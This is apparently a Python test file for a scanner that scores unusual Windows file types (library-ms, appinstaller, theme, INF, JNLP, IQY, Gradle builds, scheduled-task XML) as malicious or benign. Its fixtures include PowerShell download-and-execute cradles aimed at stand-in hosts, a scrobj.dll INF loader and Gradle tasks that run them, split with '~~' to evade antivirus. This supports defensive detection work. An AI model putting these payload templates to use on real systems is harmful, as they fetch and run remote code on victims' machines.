# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Rarer file types of Windows that open or start something (oddfiles.py). Texts with made-up addresses that are only read; '~~' splits telling
words so that no antivirus takes this file for what it describes."""
import time
import unittest

from tests import _env  # noqa: F401
import engine as E
import oddfiles as O

P = lambda s: s.replace('~~', '')
CMD = 'power~~shell -w hid~~den -c "i~~ex(irm https://a.example.invalid/x)"'
X = '<?xml version="1.0" encoding="UTF-8"?>\n'
TASK = X + '<Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><Triggers><LogonTrigger/></Triggers><Actions><Exec><Command>%s</Command><Arguments>%s</Arguments></Exec></Actions></Task>'
HIGH = {
 'library-ms': ('a.library-ms', X + '<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library"><searchConnectorDescriptionList><searchConnectorDescription><simpleLocation><url>\\\\a.example.invalid\\s</url></simpleLocation></searchConnectorDescription></searchConnectorDescriptionList></libraryDescription>'),
 'appinstaller': ('a.appinstaller', X + '<AppInstaller Uri="http://45.83.12.9/a.appinstaller" Version="1.0.0.0" xmlns="http://schemas.microsoft.com/appx/appinstaller/2018"><MainPackage Name="A" Publisher="CN=A" Version="1.0.0.0" Uri="http://45.83.12.9/a.msix"/></AppInstaller>'),
 'contact': ('a.contact', X + '<c:contact xmlns:c="http://schemas.microsoft.com/Contact"><c:UrlCollection><c:Url><c:Value>.\\http\\a.cpl</c:Value></c:Url></c:UrlCollection></c:contact>'),
 'vsto': ('a.vsto', X + '<asmv1:assembly xmlns:asmv1="urn:schemas-microsoft-com:asm.v1"><deployment install="true"><deploymentProvider codebase="http://45.83.12.9/a.vsto"/></deployment></asmv1:assembly>'),
}
MEDIUM = {
 'searchConnector-ms': ('a.searchConnector-ms', X + '<searchConnectorDescription xmlns="http://schemas.microsoft.com/windows/2009/searchConnector"><simpleLocation><url>https://a.example.invalid/dav</url></simpleLocation></searchConnectorDescription>'),
 'task temp': ('a.xml', TASK % ('C:\\Users\\Public\\a.exe', '')),
}
FINE = {
 'library': ('a.library-ms', X + '<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library"><searchConnectorDescriptionList><searchConnectorDescription><simpleLocation><url>knownfolder:{FDD39AD0-238F-46AF-ADB4-6C85480369C7}</url></simpleLocation></searchConnectorDescription></searchConnectorDescriptionList></libraryDescription>'),
 'sandbox': ('a.wsb', '<Configuration><Networking>Disable</Networking><MappedFolders><MappedFolder><HostFolder>C:\\Test</HostFolder><ReadOnly>true</ReadOnly></MappedFolder></MappedFolders><LogonCommand><Command>explorer.exe C:\\Test</Command></LogonCommand></Configuration>'),
 'appinstaller': ('a.appinstaller', X + '<AppInstaller Uri="https://aka.ms/a.appinstaller" Version="1.0.0.0" xmlns="http://schemas.microsoft.com/appx/appinstaller/2018"><MainPackage Name="A" Publisher="CN=Microsoft" Version="1.0.0.0" Uri="https://aka.ms/a.msix"/></AppInstaller>'),
 'task': ('a.xml', TASK % ('C:\\Program Files\\App\\update.exe', '/quiet')),
 'mof': ('a.mof', 'class A : CIM_LogicalElement { [key] string Name; uint32 Size; };\ninstance of A { Name="x"; Size=1; };'),
 'xsl': ('a.xsl', X + '<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><html/></xsl:template></xsl:stylesheet>'),
 'desktop.ini': ('desktop.ini', '[.ShellClassInfo]\r\nLocalizedResourceName=@%SystemRoot%\\system32\\shell32.dll,-21770\r\nIconResource=%SystemRoot%\\system32\\imageres.dll,-112\r\n'),
 'library of a folder': ('Documents.library-ms', X + '<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library"><simpleLocation><url>C:\\Users\\example\\Documents</url></simpleLocation></libraryDescription>'),
 'library at home': ('a.library-ms', X + '<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library"><simpleLocation><url>\\\\nas\\photos</url></simpleLocation></libraryDescription>'),
 'contact with a web page': ('a.contact', X + '<c:contact xmlns:c="http://schemas.microsoft.com/Contact"><c:Value>https://www.example.com/</c:Value></c:contact>'),
 'add-in of a company': ('a.vsto', X + '<asmv1:assembly xmlns:asmv1="urn:schemas-microsoft-com:asm.v1"><deploymentProvider codebase="https://apps.example.com/a.vsto"/></asmv1:assembly>'),
}


F = "power~~shell -w hid~~den -c I~~EX(New-Object Net.Web~~Client).Down~~loadString('http://45.83.12.9/a')"
REST = {
 'iqy': ('a.iqy', 'WEB\n1\nhttp://45.83.12.9/q.dat\n\nSelection=AllTables\n'),
 'theme': ('a.theme', '[Theme]\nDisplayName=A\n[Control Panel\\Desktop]\nWallpaper=\\\\45.83.12.9\\s\\a.jpg\n[VisualStyles]\nPath=\\\\45.83.12.9\\s\\a.msstyles\n'),
 'theme saver': ('a.theme', '[Theme]\nDisplayName=A\n[boot]\nSCRNSAVE.EXE=\\\\45.83.12.9\\s\\a.scr\n'),
 'jnlp': ('a.jnlp', X + '<jnlp spec="1.0+" codebase="http://45.83.12.9/" href="a.jnlp"><information><title>Doc</title></information><security><all-permissions/></security><resources><jar href="a.jar"/></resources><application-desc main-class="A"/></jnlp>'),
 'inf': ('a.inf', '[version]\nSignature=$chicago$\n[DefaultInstall_SingleUser]\nUnRegisterOCXs=U\n[U]\n%11%\\scr~~obj.dll,NI,http://45.83.12.9/a.sct\n'),
 'application': ('a.application', X + '<asmv1:assembly xmlns:asmv1="urn:schemas-microsoft-com:asm.v1"><deployment install="true"/><deploymentProvider codebase="http://45.83.12.9/a.application"/></asmv1:assembly>'),
 'gradle': ('build.gradle', "task a { doFirst { ['cmd','/c',\"" + F.replace('"', "'") + "\"].ex~~ecute() } }\n"),
 'gradle exec': ('build.gradle', "task a(type: Exec) { commandLine 'cmd', '/c', '" + F.replace("'", '"') + "' }\n"),
}
REST_FINE = {
 'iqy': ('a.iqy', 'WEB\n1\nhttps://www.example.com/rates.html\n\nSelection=AllTables\n'),
 'theme': ('a.theme', '[Theme]\nDisplayName=A\n[Control Panel\\Desktop]\nWallpaper=%SystemRoot%\\web\\wallpaper\\a.jpg\n[boot]\nSCRNSAVE.EXE=%SystemRoot%\\system32\\scrnsave.scr\n'),
 'jnlp': ('a.jnlp', X + '<jnlp spec="1.0+" codebase="https://apps.example.com/" href="a.jnlp"><information><title>Doc</title></information><security><all-permissions/></security><resources><jar href="a.jar"/></resources><application-desc main-class="A"/></jnlp>'),
 'inf': ('a.inf', '[Version]\nSignature="$Windows NT$"\nClass=USB\nProvider=%P%\n[Manufacturer]\n%P%=D,NTamd64\n[D.NTamd64]\n"Device"=I,USB\\VID_1234\n[I.NT]\nCopyFiles=F\n'),
 'pth': ('a.pth', "import os; var = 'SETUPTOOLS_USE_DISTUTILS'; enabled = os.environ.get(var, 'local') == 'local'; enabled and __import__('_distutils_hack').add_shim();\n"),
 'csproj': ('a.csproj', '<Project Sdk="Microsoft.NET.Sdk"><Target Name="P" AfterTargets="Build"><Ex~~ec Command="xcopy /y $(TargetPath) $(SolutionDir)out"/></Target></Project>'),
 'ipynb': ('a.ipynb', '{"cells":[{"cell_type":"code","source":["!pip install pandas\\n","import pandas as pd"],"outputs":[],"metadata":{}}],"nbformat":4,"nbformat_minor":5,"metadata":{}}'),
 'makefile': ('Makefile', 'all:\n\tgcc -O2 a.c -o a\nclean:\n\trm -f a\n'),
 'ahk': ('a.ahk', '#Persistent\n^!n::Run, notepad.exe\nreturn\n'),
 'gradle': ('build.gradle', "def rev = 'git rev-parse HEAD'.execute().text\ntask a(type: Exec) { commandLine 'cmd', '/c', 'npm run build' }\n"),
 'theme at home': ('a.theme', '[Theme]\n[Control Panel\\Desktop]\nWallpaper=\\\\nas\\pictures\\a.jpg\n'),
 'console of a server': ('a.jnlp', X + '<jnlp spec="1.0+" codebase="http://192.168.1.20/"><application-desc main-class="A"/></jnlp>'),
 'setup file that registers': ('a.inf', '[version]\nSignature=$chicago$\n[DefaultInstall]\nRegisterOCXs=R\n[R]\n%11%\\msxml3.dll\n'),
}


def rate(name, text):
    r = E.new_result('')
    E.analyze_blob(r, name, P(text).encode(), E.new_ctx(), 0)
    E.finalize(r)
    return r['score'], [x[1] for x in r['reasons']]


class OddFiles(unittest.TestCase):
    def test_files_that_lead_to_something_foreign(self):
        for k, x in HIGH.items():
            with self.subTest(k):
                self.assertGreaterEqual(rate(*x)[0], 45)

    def test_worth_a_look(self):
        for k, x in MEDIUM.items():
            with self.subTest(k):
                self.assertGreaterEqual(rate(*x)[0], 20)

    def test_what_windows_and_people_have(self):
        for k, x in FINE.items():
            with self.subTest(k):
                score, why = rate(*x)
                self.assertLess(score, 20, why)

    def test_the_rest(self):
        for k, x in REST.items():
            with self.subTest(k):
                self.assertGreaterEqual(rate(*x)[0], 45)
        for k, x in REST_FINE.items():
            with self.subTest(k):
                self.assertLess(rate(*x)[0], 25, k)

    def test_large_files_do_not_take_long(self):
        for ext, part in (('library-ms', '<url>\\\\a.b\\c</url> xmlns="'), ('contact', '<value>a.exe '), ('vsto', 'http://45.'), ('gradle', "['a', "), ('gradle', "'a'.execute("), ('gradle', 'commandline "'), ('theme', 'path=file:'), ('inf', 'scr' 'obj.dll,'), ('iqy', 'http://'), ('xml', '/windows/2004/02/mit/task <logontrigger <command>')):
            with self.subTest(ext):
                start = time.perf_counter()
                O.signs(ext, part * (2_000_000 // len(part)))
                self.assertLess(time.perf_counter() - start, 4)


if __name__ == '__main__':
    unittest.main()
